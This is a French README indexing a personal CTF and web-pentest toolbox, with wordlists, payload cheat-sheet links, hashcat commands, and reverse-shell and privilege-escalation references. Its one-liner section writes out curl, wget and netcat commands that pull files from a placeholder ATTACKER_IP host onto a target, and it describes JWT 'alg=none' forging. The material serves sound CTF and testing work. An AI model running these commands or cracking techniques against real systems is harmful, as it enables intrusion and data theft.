# Toolbox

Index centralisé (« single source of truth ») pour les CTF, le pentest web, le réseau, l'encodage, la privesc et le développement CLI.

**Accès rapide :** [Wordlists](#wordlists) · [Payloads](#payloads) · [Outils & Références](#tools) · [One-liners (TTY & Transferts)](#one-liners) · [Scripts](#scripts) · [Utilisation CLI & Web](#cli-et-github-pages)

```text
toolbox/
├── README.md           # Index central avec liens externes + ancres internes
├── wordlists/          # Listes courtes maison (quick-fuzz, extensions, params, JWT, UA)
├── payloads/           # Payloads prêts à copier-coller (SQLi, XSS, SSTI, LFI, XXE, Deser)
├── oneliners/          # Commandes prêtes à l'emploi (TTY, transferts, pivoting, tcpdump)
└── scripts/            # Utilitaires CLI persos (décodeur JWT local, encodeur multi-formats)
```

---

<a id="wordlists"></a>
## Wordlists & Dicos

### Listes locales (accès instantané)
- [`wordlists/quick-fuzz.txt`](wordlists/quick-fuzz.txt) — 397 entrées ultra-ciblées (`.git`, `.env`, `backup.zip`, `admin`, `api/v1`, `swagger.json`, `actuator`…) à lancer en 2 secondes avant un gros bruteforce :
  ```bash
  ffuf -u http://TARGET/FUZZ -w wordlists/quick-fuzz.txt -mc 200,204,301,302,307,401,403
  ```
- [`wordlists/extensions.txt`](wordlists/extensions.txt) — Extensions courantes (web, backups, configs, archives).
- [`wordlists/params.txt`](wordlists/params.txt) — Noms de paramètres GET/POST fréquents pour le fuzzing.
- [`wordlists/jwt-secrets.txt`](wordlists/jwt-secrets.txt) — Secrets faibles classiques pour casser du JWT `HS256`.
- [`wordlists/user-agents.txt`](wordlists/user-agents.txt) — User-Agents courants (navigateurs, bots, CLI).

### Références externes
- [**SecLists**](https://github.com/danielmiessler/SecLists) — La référence complète :
  - [Discovery / Web-Content](https://github.com/danielmiessler/SecLists/tree/master/Discovery/Web-Content) (`raft-*`, `common.txt`, `directory-list-2.3-medium.txt`)
  - [Passwords](https://github.com/danielmiessler/SecLists/tree/master/Passwords) (`rockyou.txt.tar.gz`, `Leaked-Databases`, `Default-Credentials`)
  - [Fuzzing](https://github.com/danielmiessler/SecLists/tree/master/Fuzzing) (SQLi, XSS, LFI, SSTI, formats spéciaux)
  ```bash
  git clone --depth 1 https://github.com/danielmiessler/SecLists.git
  ```
- [**Assetnote Wordlists**](https://wordlists.assetnote.io/) — Wordlists modernes générées à partir de données réelles (routes API, endpoints cloud, sous-domaines, paramètres).

---

<a id="payloads"></a>
## Payloads & Bypasses

### Fiches locales (les 5-10 vecteurs qui débloquent 80 % des cas)
| Catégorie | Fiche locale | PayloadsAllTheThings | HackTricks |
| :--- | :--- | :--- | :--- |
| **SQL Injection** | [`payloads/sqli.md`](payloads/sqli.md) | [PATT - SQLi](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection) | [HT - SQLi](https://book.hacktricks.xyz/pentesting-web/sql-injection) |
| **SSTI** | [`payloads/ssti.md`](payloads/ssti.md) | [PATT - SSTI](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection) | [HT - SSTI](https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection) |
| **LFI & Wrappers** | [`payloads/lfi-wrappers.md`](payloads/lfi-wrappers.md) | [PATT - File Inclusion](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion) | [HT - LFI](https://book.hacktricks.xyz/pentesting-web/file-inclusion) |
| **XSS** | [`payloads/xss.md`](payloads/xss.md) | [PATT - XSS](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection) | [HT - XSS](https://book.hacktricks.xyz/pentesting-web/xss-cross-site-scripting) |
| **XXE** | [`payloads/xxe.md`](payloads/xxe.md) | [PATT - XXE](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection) | [HT - XXE](https://book.hacktricks.xyz/pentesting-web/xxe-xee-xml-external-entity) |
| **Deserialization** | [`payloads/deserialization.md`](payloads/deserialization.md) | [PATT - Deserialization](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Deserialization) | [HT - Deserialization](https://book.hacktricks.xyz/pentesting-web/deserialization) |

Clone complet de référence :
```bash
git clone --depth 1 https://github.com/swisskyrepo/PayloadsAllTheThings.git
```

---

<a id="tools"></a>
## Outils en ligne & Références rapides

### Web, Encodage & Crypto
- [**CyberChef**](https://gchq.github.io/CyberChef/) — Le couteau suisse web du GCHQ (encodages, chiffrement, compression, parsing binaire, recettes chaînées).
- [**JWT.io**](https://jwt.io/) — Inspection rapide de JSON Web Tokens *(règle d'or : ne jamais envoyer un vrai token sensible en ligne — utiliser [`scripts/jwt_decode.py`](scripts/jwt_decode.py) en local)*.
- [**CrackStation**](https://crackstation.net/) / [**Hashes.com**](https://hashes.com/en/decrypt/hash) — Lookup instantané de hashes courants via rainbow tables.
- [**Hashcat**](https://hashcat.net/hashcat/) — Cassage GPU/CPU (exemples **MD5** : `-m 0` brut, `-m 20` salé `md5($salt.$pass)`) :
  ```bash
  # Attaque par dictionnaire (-a 0)
  hashcat -m 0 -a 0 hashes.txt rockyou.txt

  # Attaque par dictionnaire avec règles
  hashcat -m 0 -a 0 hashes.txt rockyou.txt -r rules/best64.rule

  # Attaque par masque / brute-force (-a 3), ex. 4 chiffres
  hashcat -m 0 -a 3 hashes.txt ?d?d?d?d

  # MD5 salé en préfixe (-m 20, format hash:salt — ex. APOP POP3)
  hashcat -m 20 -a 0 apop.hash rockyou.txt

  # Afficher les hash déjà cassés (depuis le potfile)
  hashcat -m 0 hashes.txt --show
  ```

### Shells & Privilege Escalation
- [**RevShells**](https://www.revshells.com/) — Générateur de reverse shells (Bash, Python, PHP, PowerShell, Netcat, Socat) + listeners.
- [**GTFOBins**](https://gtfobins.github.io/) — Binaires Unix exploitables pour contourner des restrictions locales / privesc (`sudo`, SUID, capabilities).
- [**LOLBAS**](https://lolbas-project.github.io/) — Living Off The Land Binaries and Scripts sous Windows (exécution, téléchargement, bypasses).

---

<a id="one-liners"></a>
## One-liners (Mémo « Transfert & TTY »)

Fiches détaillées :
- [`oneliners/tty-transfer.md`](oneliners/tty-transfer.md) — Stabilisation TTY + transferts bidirectionnels.
- [`oneliners/pivoting.md`](oneliners/pivoting.md) — SSH tunneling, `sshuttle`, `chisel`, `socat`.
- [`oneliners/tcpdump.md`](oneliners/tcpdump.md) — Filtres `tcpdump` et `tshark` pour CTF.

### Stabilisation TTY express
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z puis en local :
stty raw -echo; fg
# Puis Entrée x2 et :
export TERM=xterm-256color
```

### Transferts de fichiers express
```bash
# Serveur HTTP attaquant
python3 -m http.server 8000

# Récupérer sur la cible
curl http://ATTACKER_IP:8000/file -o /tmp/file
wget http://ATTACKER_IP:8000/file -O /tmp/file

# Netcat (réception -> envoi)
nc -lnvp 4444 > file
nc -w 3 TARGET_IP 4444 < file

# Base64 copy-paste (sans réseau)
base64 -w 0 file; echo
echo "BASE64_DATA" | base64 -d > file
```

---

<a id="scripts"></a>
## Scripts CLI persos

- [`scripts/jwt_decode.py`](scripts/jwt_decode.py) — Décode un JWT hors-ligne, forge `alg=none`, et teste une wordlist HS256 :
  ```bash
  python3 scripts/jwt_decode.py "<JWT>" -w wordlists/jwt-secrets.txt
  python3 scripts/jwt_decode.py "<JWT>" --none
  ```
- [`scripts/encode.py`](scripts/encode.py) — Encode/décode rapidement en CLI (`b64`, `hex`, `url`, `html`, `rot13`) :
  ```bash
  python3 scripts/encode.py url "' OR 1=1-- -"
  python3 scripts/encode.py b64 -d "SGVsbG8="
  ```

---

<a id="cli-et-github-pages"></a>
## Astuce : utiliser la toolbox sans quitter le terminal

### 1. Consultation CLI locale (`~/.bashrc`)
Cloner le dépôt dans `~/toolbox`, puis ajouter dans `~/.bashrc` (ou `~/.zshrc`) :
```bash
# Ouvrir l'index instantanément
alias tb='vi ~/toolbox/README.md'

# Rechercher un payload / une commande dans toute la toolbox (avec grep ou fzf)
tbg() { grep -rn --color=always -i "$1" ~/toolbox/{payloads,oneliners,wordlists,scripts,README.md}; }
tbf() { find ~/toolbox -maxdepth 3 -type f -not -path '*/.git/*' | fzf --preview 'cat {}'; }
```

### 2. GitHub Pages en mode « wiki perso »
Pour consulter cette page depuis n'importe quelle machine ou navigateur isolé :
1. Aller dans **Settings -> Pages** sur GitHub.
2. Source : **Deploy from a branch** (`main` / `/ (root)`).
3. GitHub Pages rendra automatiquement ce `README.md` avec un thème Jekyll minimal.
